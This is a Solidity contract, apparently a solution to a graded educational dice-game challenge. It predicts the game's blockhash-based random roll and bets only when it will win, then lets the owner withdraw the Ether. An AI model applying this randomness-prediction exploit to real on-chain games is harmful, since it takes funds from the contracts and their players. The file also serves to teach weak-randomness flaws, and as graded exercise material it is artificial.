pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    receive() external payable {}

    function riggedRoll() public {
        uint256 required = 0.002 ether;
        if (address(this).balance < required) {
            revert NotEnoughETH(required, address(this).balance);
        }

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("Predicted roll:", roll);

        if (roll > 5) {
            revert NotWinningRoll(roll);
        }

        diceGame.rollTheDice{value: required}();
    }

    function withdraw(address _addr, uint256 _amount) public onlyOwner {
        if (address(this).balance < _amount) {
            revert InsufficientBalance(_amount, address(this).balance);
        }

        (bool sent, ) = _addr.call{value: _amount}("");
        require(sent, "Failed to send Ether");
    }
}